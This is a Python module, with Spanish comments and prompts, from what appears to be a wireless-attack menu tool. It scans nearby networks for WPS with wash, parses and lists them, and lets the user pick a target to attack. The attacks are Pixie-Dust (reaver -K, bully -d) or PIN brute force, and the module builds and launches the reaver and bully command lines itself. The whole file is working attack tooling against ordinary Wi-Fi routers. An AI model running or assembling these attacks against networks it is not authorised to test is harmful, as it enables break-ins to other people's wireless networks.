#!/usr/bin/env python3
"""WPS: reconocimiento (wash) y ataques activos (reaver / bully)."""

import os
import re
import signal
import subprocess
import tempfile
import time

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, RESET,
    requireTools, toolInstalled, setChannel,
)
from config.logEvent import logEvent


# Un BSSID valido al inicio de linea marca una fila de datos de wash.
_MAC_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}")

# Tokens de la columna "Lck" / "WPS Locked" segun la version de wash.
_LOCKED_TOKENS = {"yes", "locked"}
_UNLOCKED_TOKENS = {"no", "unlocked"}


def scanWPS():
    """Menu de escaneo WPS: ventana visual o seleccion interactiva de objetivo.

    Comprueba que wash este instalado y que exista una interfaz en modo
    monitor, y delega en el modo elegido por el usuario.

    Returns:
        None.
    """
    if not requireTools("wash"):
        return
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return

    print(f"\n{GRAY}Escaneo de redes con WPS activo en {iface}:{RESET}")
    print("1. Escaneo visual en ventana (wash)")
    print("2. Escanear, listar y elegir red para atacar su WPS")
    print("0. Cancelar")

    sel = input("Elige una opcion: ").strip()
    if sel == "1":
        _visualScanWPS(iface)
    elif sel == "2":
        _interactiveScanWPS(iface)
    else:
        return


def _visualScanWPS(iface):
    """Lanza wash en una ventana externa para listar los APs con WPS.

    Args:
        iface: Interfaz en modo monitor sobre la que escanear.

    Returns:
        None.
    """
    print(f"\n{YELLOW}[*] Escaneando redes con WPS activo...{RESET}")
    print(f"{GRAY}    Se abrira una ventana con wash. Cierrala para terminar.{RESET}")

    proc = launchInTerminal(
        "Escaneo WPS (wash)",
        f"wash -i {iface}",
        keepOpen=True,
    )
    if not proc:
        return
    logEvent("Escaneo WPS con wash")
    input("\nENTER para volver al menu...")


def _runTimedWash(iface, outFile, seconds=15):
    """Ejecuta wash durante N segundos y vuelca su salida a un fichero.

    Se usa stdbuf (si esta disponible) para forzar buffering por linea y evitar
    perder datos al terminar el proceso con SIGINT.

    Args:
        iface: Interfaz en modo monitor.
        outFile: Ruta del fichero donde volcar la salida de wash.
        seconds: Duracion del escaneo en segundos.

    Returns:
        bool: True si wash llego a ejecutarse, False si no pudo lanzarse.
    """
    cmd = ["wash", "-i", iface]
    if toolInstalled("stdbuf"):
        cmd = ["stdbuf", "-oL"] + cmd

    print(f"{GRAY}    Escaneando {seconds}s... (Ctrl+C para cortar antes){RESET}")

    try:
        handle = open(outFile, "w", encoding="utf-8", errors="ignore")
    except OSError as e:
        print(f"{RED}[!] No se pudo crear el fichero temporal: {e}{RESET}")
        return False

    try:
        with handle:
            try:
                proc = subprocess.Popen(cmd, stdout=handle, stderr=subprocess.STDOUT)
            except OSError as e:
                print(f"{RED}[!] No se pudo iniciar wash: {e}{RESET}")
                return False

            try:
                for left in range(seconds, 0, -1):
                    print(f"  ... {left:>2}s", end="\r", flush=True)
                    time.sleep(1)
            except KeyboardInterrupt:
                pass
            print(" " * 20, end="\r")

            # SIGINT permite que wash cierre limpiamente y vacie su buffer.
            try:
                proc.send_signal(signal.SIGINT)
            except Exception:
                try:
                    proc.terminate()
                except Exception:
                    pass

            try:
                proc.wait(timeout=5)
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass
    except Exception as e:
        print(f"{RED}[!] Error durante el escaneo WPS: {e}{RESET}")
        return False

    return True


def _parseWashOutput(text):
    """Parsea la salida de texto de wash en una lista de redes WPS.

    El inicio de la columna ESSID se detecta por la posicion de la cabecera,
    de modo que se respeta el nombre aunque contenga espacios, con independencia
    de la version de wash. El canal se toma del segundo token y el estado de
    bloqueo se detecta buscando el token Yes/No de la columna "Lck".

    Args:
        text: Salida completa capturada de wash.

    Returns:
        list[dict]: Redes con claves bssid, ch, essid y locked. Se deduplica por
        BSSID conservando la ultima aparicion.
    """
    networks = {}
    essidStart = None

    for rawLine in text.splitlines():
        line = rawLine.rstrip("\n")
        low = line.lower()

        # Cabecera: localizamos donde empieza la columna ESSID.
        if essidStart is None and "bssid" in low and "essid" in low:
            essidStart = low.find("essid")
            continue

        candidate = line.strip()
        if not _MAC_RE.match(candidate):
            continue

        tokens = candidate.split()
        if len(tokens) < 2:
            continue

        bssid = tokens[0].upper()

        ch = tokens[1]
        if not ch.isdigit():
            ch = next(
                (t for t in tokens[1:] if t.isdigit() and 0 < int(t) < 200),
                ch,
            )

        locked = False
        for tok in tokens[2:]:
            tl = tok.lower()
            if tl in _LOCKED_TOKENS:
                locked = True
                break
            if tl in _UNLOCKED_TOKENS:
                locked = False
                break

        essid = ""
        if essidStart is not None and len(line) > essidStart:
            essid = line[essidStart:].strip()
        if not essid:
            essid = "(Red Oculta)"

        networks[bssid] = {
            "bssid": bssid,
            "ch": ch,
            "essid": essid,
            "locked": locked,
        }

    return list(networks.values())


def _interactiveScanWPS(iface):
    """Escanea WPS, lista las redes encontradas y permite atacar la elegida.

    Args:
        iface: Interfaz en modo monitor.

    Returns:
        None.
    """
    raw = input("Tiempo de escaneo en segundos [15]: ").strip()
    seconds = int(raw) if raw.isdigit() and int(raw) > 0 else 15

    tmpDir = tempfile.gettempdir()
    outFile = os.path.join(tmpDir, f"wash_result_{os.getpid()}.txt")

    try:
        ok = _runTimedWash(iface, outFile, seconds=seconds)
        if not ok:
            return

        try:
            with open(outFile, "r", encoding="utf-8", errors="ignore") as f:
                text = f.read()
        except OSError as e:
            print(f"{RED}[!] No se pudo leer la salida de wash: {e}{RESET}")
            return
    finally:
        try:
            os.remove(outFile)
        except OSError:
            pass

    networks = _parseWashOutput(text)
    if not networks:
        print(f"{YELLOW}[!] No se encontraron redes con WPS activo.{RESET}")
        return

    logEvent(f"Escaneo WPS interactivo: {len(networks)} red(es) con WPS")

    print(f"\n{'N.':<4} {'BSSID':<20} {'CH':<4} {'WPS':<10} ESSID")
    print("-" * 70)
    for i, net in enumerate(networks, 1):
        if net["locked"]:
            state = f"{RED}bloqueado{RESET}"
        else:
            state = f"{GREEN}abierto{RESET}"
        print(
            f"{i:<4} {net['bssid']:<20} {net['ch']:<4} {state:<19} {net['essid']}"
        )

    print(f"\n{GRAY}Los APs con WPS bloqueado rara vez son vulnerables a Pixie-Dust.{RESET}")
    print("0. Volver al menu")

    while True:
        sel = input("Selecciona la red a atacar: ").strip()
        if sel == "0":
            return
        if not sel.isdigit():
            print(f"{YELLOW}[!] Seleccion invalida. Introduce un numero.{RESET}")
            continue
        num = int(sel)
        if num < 1 or num > len(networks):
            print(f"{YELLOW}[!] Objetivo fuera de rango.{RESET}")
            continue
        attackWPS(networks[num - 1])
        return


def attackWPS(target):
    """Ataque WPS activo contra el objetivo: Pixie-Dust o bruteforce."""
    if not target:
        print(f"{RED}[!] No hay red seleccionada.{RESET}")
        return
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return

    bssid = target["bssid"]
    ch = target["ch"]
    setChannel(iface, ch)

    print(f"\n{GRAY}Objetivo WPS: {target['essid']} ({bssid}) canal {ch}{RESET}")
    print("1. Pixie-Dust (reaver -K)  [rapido]")
    print("2. Bruteforce de PIN (reaver)  [lento]")
    if toolInstalled("bully"):
        print("3. Pixie-Dust con bully")
    print("0. Cancelar")

    sel = input("Elige el ataque: ").strip()

    if sel == "1":
        if not requireTools("reaver"):
            return
        cmd = f"reaver -i {iface} -b {bssid} -c {ch} -K 1 -vv"
        title = "WPS Pixie-Dust (reaver)"
    elif sel == "2":
        if not requireTools("reaver"):
            return
        cmd = f"reaver -i {iface} -b {bssid} -c {ch} -vv"
        title = "WPS Bruteforce (reaver)"
    elif sel == "3" and toolInstalled("bully"):
        cmd = f"bully -b {bssid} -c {ch} -d -v 3 {iface}"
        title = "WPS Pixie-Dust (bully)"
    else:
        return

    print(f"{YELLOW}[*] Lanzando {title}. Puede tardar; observa la ventana.{RESET}")
    proc = launchInTerminal(title, cmd, keepOpen=True)
    if not proc:
        return
    logEvent(f"Ataque WPS ({title}) contra {bssid}")
    input("\nENTER para volver al menu (el ataque sigue en su ventana)...")
